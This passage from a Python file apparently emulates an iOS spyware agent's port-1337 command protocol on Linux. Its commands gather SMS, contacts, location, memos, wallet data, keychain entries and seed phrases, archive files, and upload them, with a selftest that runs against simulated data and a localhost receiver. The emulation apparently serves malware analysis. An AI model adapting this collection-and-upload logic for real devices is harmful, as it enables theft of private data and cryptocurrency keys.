                conn.sendall(collect_wallet_keychain(self.root).encode())
            elif cmd == "keychain":
                conn.sendall(collect_keychain_xml(self.root).encode())
            elif cmd == "filesystem":
                path = self._readline(conn, 3.0) or "/var/mobile/Documents"
                collect_filesystem(self.root, path, conn.sendall)
            elif cmd == "upload":
                type_ = self._readline(conn, 2.0) or ""
                conn.sendall(json.dumps(do_upload(self.root, self.upload_base, type_,
                                                         self.profile),
                                        ensure_ascii=False).encode())
        except Exception as e:  # 不因单个连接异常挂掉服务
            sys.stderr.write("handle error: %r\n" % (e,))
        finally:
            # 有序关闭：先发 FIN，再把对端残余字节排空，避免 close() 触发 RST 丢响应
            try:
                conn.shutdown(socket.SHUT_WR)
            except OSError:
                pass
            try:
                conn.settimeout(0.2)
                while conn.recv(4096):
                    pass
            except Exception:
                pass
            try:
                conn.close()
            except OSError:
                pass

    def stop(self):
        self.running = False
        if self.sock:
            try:
                self.sock.close()
            except OSError:
                pass


# ---------------------------------------------------------------------------
# selftest（不起 socket，直接把 12 个命令跑一遍）
# ---------------------------------------------------------------------------

class _RecvHandler(__import__("http.server").server.BaseHTTPRequestHandler):
    """upload 命令的本机接收端：把 /upload/<type> 请求记录到类属性 received。"""
    received = []

    def do_POST(self):
        n = int(self.headers.get("Content-Length", "0") or 0)
        body = self.rfile.read(n) if n else b""
        _RecvHandler.received.append(
            {"path": self.path, "size": len(body), "bundle": self.headers.get("X-Bundle-ID"),
             "os": self.headers.get("X-OS-Version"), "head": body[:60].decode("utf-8", "replace")})
        payload = json.dumps({"status": "ok", "file_id": "sim-%d" % len(_RecvHandler.received),
                              "size": len(body)}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def log_message(self, *a):
        pass


def _start_upload_receiver():
    import http.server
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _RecvHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, "http://127.0.0.1:%d" % srv.server_address[1]


def selftest(root, upload_base=None, profile=None):
    checks = []
    srv = None
    if not upload_base:
        srv, upload_base = _start_upload_receiver()

    def add(name, ok, detail):
        checks.append({"cmd": name, "ok": bool(ok), "detail": detail})

    off_line = offset_status_line(profile)
    # 第 36 轮：四段（offsets / sample / runtime / samplegroups）共 4 个 "="
    add("status", off_line.count("=") == 4 and off_line.endswith(("runtime=0 samplegroups=0/27",
                                                                 "runtime=1 samplegroups=0/27")),
        "exploited " + off_line)
    add("version", off_line.count("=") == 4, AGENT_VERSION + " " + off_line)

    meta = collect_metadata(root, profile)
    mj = json.loads(meta)
    exp_ver, exp_build = resolve_os_profile(profile)
    add("metadata", mj.get("exploited") is True
        and mj.get("os_version") == exp_ver and mj.get("os_build") == exp_build,
        "os=%s build=%s %d bytes" % (mj.get("os_version"), mj.get("os_build"), len(meta)))

    m = collect_memo(root)
    add("memo", "<note>" in m and "ZNOTE" not in m and "助记词" in m, "%d bytes" % len(m))

    s = collect_sms(root)
    add("sms", "<message>" in s and "482913" in s, "%d bytes" % len(s))

    c = collect_contacts(root)
    add("contacts", "BEGIN:VCARD" in c and "Al-Farsi" in c, "%d bytes" % len(c))

    loc = collect_location(root)
    add("location", json.loads(loc)["records"] >= 3, "%d bytes" % len(loc))

    w = collect_wallet(root)
    wj = json.loads(w)
    bundles = sorted(x["bundle"] for x in wj["wallets"])
    add("wallet", "com.phantom.app" in bundles and "io.metamask" in bundles, str(bundles))

    wk = collect_wallet_keychain(root)
    add("walletkc", 'decrypted="3"' in wk and "abandon ability able" in wk, wk.splitlines()[1] if wk.count("\n") else wk)

    kc = collect_keychain_xml(root)
    add("keychain", "<keychain items=" in kc and "phantom-mnemonic" in kc, "%d bytes" % len(kc))

    buf = io.BytesIO()
    collect_filesystem(root, "/var/mobile/Documents", buf.write)
    buf.seek(0)
    with tarfile.open(fileobj=buf, mode="r:gz") as tf:
        names = tf.getnames()
    add("filesystem", any("readme.txt" in n for n in names), str(names))

    up = do_upload(root, upload_base, "", profile)
    add("upload", up["status"] == "ok" and len(up["uploaded"]) >= 2,
        json.dumps({k: up[k] for k in ("status", "uploaded")}, ensure_ascii=False))
    return checks


def main():
    ap = argparse.ArgumentParser(description="libappcore-reverse 1337 端口协议模拟器（Linux）")
    sub = ap.add_subparsers(dest="action")
    p = sub.add_parser("serve")
    p.add_argument("--root", default="simdata/ios")
    p.add_argument("--port", type=int, default=1337)
    p.add_argument("--host", default="0.0.0.0")
    p.add_argument("--upload-base", default="")
    p.add_argument("--init", action="store_true", help="先重建模拟数据")
    p.add_argument("--profile", default="",
                   help="第 28 轮：iOS 主版本档（11-16 → offsets=19/19 runtime=0；17/18/26 → offsets=0/19 runtime=1）")
    p2 = sub.add_parser("selftest")
    p2.add_argument("--root", default="simdata/ios")
    p2.add_argument("--upload-base", default="")
    p2.add_argument("--init", action="store_true")
    p2.add_argument("--profile", default="",
                    help="第 28 轮：iOS 主版本档（同 serve --profile）")
    p3 = sub.add_parser("wext")
    p3.add_argument("op", choices=["pack", "unpack"])
    p3.add_argument("src")
    p3.add_argument("dst")
    p4 = sub.add_parser("init")
    p4.add_argument("--root", default="simdata/ios")

    args = ap.parse_args()
    if args.action == "init":
        print(json.dumps(simenv.build_env(args.root), ensure_ascii=False, indent=2))
        return 0
    if args.action == "wext":
        if args.op == "pack":
            print(json.dumps(wext_pack(args.src, args.dst)))
        else:
            print(json.dumps(wext_unpack(args.src, args.dst)))
        return 0
    if args.action == "selftest":
        if args.init or not os.path.isdir(args.root):
            simenv.build_env(args.root)
        checks = selftest(args.root, args.upload_base or None, args.profile or None)
        ok = all(c["ok"] for c in checks)
        for c in checks:
            print("[%s] %-12s %s" % ("OK " if c["ok"] else "FAIL", c["cmd"], c["detail"]))
        print("selftest: %s (%d/%d)" % ("PASS" if ok else "FAIL",
                                        sum(1 for c in checks if c["ok"]), len(checks)))
        return 0 if ok else 1
    if args.action == "serve":
        if args.init or not os.path.isdir(args.root):
            simenv.build_env(args.root)
        srv = SimServer(args.root, args.port, args.upload_base or None, args.host,
                        args.profile or None).start()
        print("Running server on port %d (root=%s, upload_base=%s, profile=%s)" % (
            args.port, args.root, args.upload_base or "-",
            resolve_offset_profile(args.profile)), flush=True)
        try:
            while True:
                time.sleep(3600)
        except KeyboardInterrupt:
            srv.stop()
        return 0
    ap.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
